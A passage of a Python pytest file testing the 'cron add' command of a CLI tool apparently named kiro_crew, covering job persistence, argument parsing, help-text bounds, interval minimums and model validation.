            patch("kiro_crew.cli_commands.sel") as sel,
            patch(
                "kiro_crew.cli_commands._vet_cron_capability_governance", return_value=None
            ) as gate,
        ):
            svc_cls.return_value.add_job.return_value = _mock_job()
            _cron(_ns(every=300))
            gate.assert_called_once_with("cron:cli_add")
            svc_cls.return_value.add_job.assert_called_once()
        assert self._denials(sel) == []
        assert capsys.readouterr().out.startswith("Added job: j1 (job) [")


# End to end against the real store


class TestRealStore:
    def test_script_cron_is_persisted_and_readable_back(self, home, capsys):
        script = _write_script()
        with patch("kiro_crew.cli_commands.sel"):
            _cron(
                _ns(
                    name="version-check",
                    message="",
                    every=3600,
                    script=f"{script}:run",
                    timeout=20,
                    timeout_secs=120,
                    persistent_session=False,
                    minimal_context=True,
                )
            )
        out = capsys.readouterr().out
        assert out.startswith("Added job: ")
        job_id = out.split()[2]
        records = json.loads((config_dir() / _CRONS_FILE).read_text(encoding="utf-8"))
        jobs = records["jobs"] if isinstance(records, dict) else records
        (row,) = [j for j in jobs if j["id"] == job_id]
        assert row["script"] == f"{str(Path(script).resolve())}:run"
        assert row["persistent_session"] is False
        assert row["minimal_context"] is True
        assert row["timeout"] == 20
        assert row["timeout_secs"] == 120
        assert row["schedule"]["every_secs"] == 3600


# argparse: the flag groups are exclusive at parse time too


class TestArgparse:
    def _main_with(self, argv: list[str], monkeypatch) -> argparse.Namespace | None:
        from kiro_crew import cli

        seen: dict[str, argparse.Namespace] = {}
        monkeypatch.setattr("kiro_crew.cli_commands._cron", lambda args: seen.update(args=args))
        monkeypatch.setattr(sys, "argv", ["kirocrew", "cron", "add", *argv])
        cli.main()
        return seen.get("args")

    def test_full_flag_set_reaches_the_handler(self, monkeypatch):
        args = self._main_with(
            [
                "nightly",
                "",
                "--cron",
                "0 3 * * *",
                "--timezone",
                "UTC",
                "--script",
                "check.py:run",
                "--timeout",
                "20",
                "--timeout-secs",
                "120",
                "--no-persistent-session",
                "--minimal-context",
                "--hide-in-chat",
                "--model",
                "auto",
            ],
            monkeypatch,
        )
        assert args is not None
        assert args.cron_expr == "0 3 * * *"
        assert args.timezone == "UTC"
        assert args.script == "check.py:run"
        assert args.timeout == 20 and args.timeout_secs == 120
        assert args.persistent_session is False
        assert args.minimal_context is True
        assert args.hide_in_chat is True
        assert args.model == "auto"

    def test_session_flags_default_to_the_store_defaults(self, monkeypatch):
        args = self._main_with(["n", "m", "--every", "300"], monkeypatch)
        assert args is not None
        assert args.persistent_session is True
        assert args.minimal_context is False
        assert args.hide_in_chat is False
        assert args.at is None and args.script == "" and args.shell_command == ""

    def test_agent_parses_with_script_so_a_bot_can_be_named(self, monkeypatch):
        # _cron_add, not argparse, decides: a Bot binds the job, a template is refused.
        args = self._main_with(
            ["n", "", "--every", "300", "--agent", "ops", "--script", "a.py:run"], monkeypatch
        )
        assert args is not None
        assert (args.agent, args.script) == ("ops", "a.py:run")

    @pytest.mark.parametrize(
        "argv",
        [
            ["n", "m", "--every", "300", "--cron", "0 9 * * *"],
            ["n", "m", "--every", "300", "--at", "5pm"],
            ["n", "", "--every", "300", "--script", "a.py:run", "--command", "ls"],
        ],
        ids=["every+cron", "every+at", "script+command"],
    )
    def test_exclusive_groups_are_a_parse_error(self, argv, monkeypatch, capsys):
        with pytest.raises(SystemExit) as exc:
            self._main_with(argv, monkeypatch)
        assert exc.value.code == 2
        assert "not allowed with argument" in capsys.readouterr().err

    def test_help_copy_numbers_track_the_production_bounds(self, monkeypatch, capsys):
        # The two flag descriptions quote ranges and defaults. Each number is
        # read back from the code that enforces it, so a bound that moves in
        # cron_service/ (model.py, execution.py) or validation.py fails here
        # instead of leaving stale prose.
        from kiro_crew import cli
        from kiro_crew.cron import _JOB_TIMEOUT_SECS, _SUBPROC_CLEANUP_ALLOWANCE_SECS
        from kiro_crew.validation import CRON_ADD_SCHEMA

        bounds = {f.name: (f.min_val, f.max_val) for f in CRON_ADD_SCHEMA.fields}
        t_min, t_max = bounds["timeout"]
        ts_min, ts_max = bounds["timeout_secs"]

        monkeypatch.setattr(sys, "argv", ["kirocrew", "cron", "add", "-h"])
        with pytest.raises(SystemExit) as exc:
            cli.main()
        assert exc.value.code == 0
        # argparse wraps help at the terminal width; collapse it before matching.
        text = " ".join(capsys.readouterr().out.split())
        assert f"({int(t_min)}..{int(t_max)};" in text
        assert f"({int(ts_min)}..{int(ts_max)}, default {_JOB_TIMEOUT_SECS})" in text
        assert f"plus {_SUBPROC_CLEANUP_ALLOWANCE_SECS}s cleanup" in text
        # The two session-shape flags quote the store's defaults. Read them
        # from CronService.add_job's signature -- the persistence owner -- so
        # a default that flips there flips this test, not just the prose.
        import inspect

        from kiro_crew.cron import CronService

        params = inspect.signature(CronService.add_job).parameters
        for flag, name in (
            ("--persistent-session", "persistent_session"),
            ("--minimal-context", "minimal_context"),
        ):
            default = params[name].default
            assert isinstance(default, bool), (name, default)
            expected = "(default on)" if default else "(default off)"
            # Anchor on the option row (`--flag, --no-flag`), which is unique;
            # the usage line spells the pair as `--flag | --no-flag`.
            start = text.index(f"{flag}, --no-{flag[2:]}")
            assert expected in text[start : start + 320], (flag, expected)
            # The CLI spec row states the same defaults as `name=Value`
            # literals; pin them to the signature as well so the spec cannot
            # say one thing while the store does another.
            spec_row = self._cli_spec_cron_row()
            assert f"`{name}={default}`" in spec_row, (name, default)

    @staticmethod
    def _cli_spec_cron_row() -> str:
        spec = Path(__file__).resolve().parents[1] / "docs" / "system-specs" / "modules" / "cli.md"
        rows = [ln for ln in spec.read_text(encoding="utf-8").splitlines() if "cron add" in ln]
        assert len(rows) == 1, rows
        return rows[0]


class TestEveryBelowTheMinimum:
    @pytest.mark.parametrize("every", [5, -5])
    def test_a_raised_interval_is_named_on_stderr(self, home, capsys, every):
        job = _stored_after_add(_ns(every=every))
        out, err = capsys.readouterr()
        assert job.schedule.every_secs == 60
        assert out.startswith("Added job: ")
        assert (
            f"Warning: an interval of {every}s is below the 60s minimum, "
            "so this job runs every 60s"
        ) in err

    def test_an_interval_at_or_above_the_minimum_warns_nothing(self, home, capsys):
        job = _stored_after_add(_ns(every=60))
        assert job.schedule.every_secs == 60
        assert "minimum" not in capsys.readouterr().err


_OFFERED = [{"model_name": "auto"}, {"model_name": "fake-model-fast"}]


class TestModelTheBackendOffers:
    """An agent job's ``--model`` is judged against the running gateway's list."""

    def test_an_unoffered_model_exits_1_with_nothing_stored(self, home, capsys, monkeypatch):
        monkeypatch.setattr(cli_models, "_fetch", lambda port: (_OFFERED, ""))
        err = _refused(_ns(every=300, model="fake-model-fats"), capsys)
        assert "fake-model-fats is not a model this backend offers" in err
        assert "fake-model-fast" in err
        assert CronService(base_dir=config_dir()).list_jobs(include_disabled=True) == []

    def test_an_offered_model_is_stored(self, home, monkeypatch):
        monkeypatch.setattr(cli_models, "_fetch", lambda port: (_OFFERED, ""))
        assert _stored_after_add(_ns(every=300, model="fake-model-fast")).model == "fake-model-fast"

    def test_a_member_job_model_is_not_judged(self, home, monkeypatch):
        fetch = MagicMock(return_value=(_OFFERED, ""))
        monkeypatch.setattr(cli_models, "_fetch", fetch)
        from kiro_crew.config import KiroCrewConfig
        from kiro_crew.config.sections import KiroCrewAgentConfig
        from kiro_crew.memory_stores import provision_member_memory

        cfg = KiroCrewConfig.load()
        cfg.agents["Mira"] = KiroCrewAgentConfig(kiro_agent="mira-template", triggers="mira")
        provision_member_memory(cfg, "Mira")
        cfg.save()
        job = _stored_after_add(_ns(every=300, agent="Mira", model="no-such-model"))
        assert job.member_id and job.model == "no-such-model"
        fetch.assert_not_called()

    def test_a_script_job_model_is_not_judged(self, home, monkeypatch):
        fetch = MagicMock(return_value=(_OFFERED, ""))
        monkeypatch.setattr(cli_models, "_fetch", fetch)
        script = _write_script()
        job = _stored_after_add(
            _ns(message="", every=3600, script=f"{script}:run", model="no-such-model")
        )
        assert job.model == "no-such-model"
        fetch.assert_not_called()

    def test_with_no_readable_list_the_job_is_stored_as_before(self, home):
        assert _stored_after_add(_ns(every=300, model="no-such-model")).model == "no-such-model"
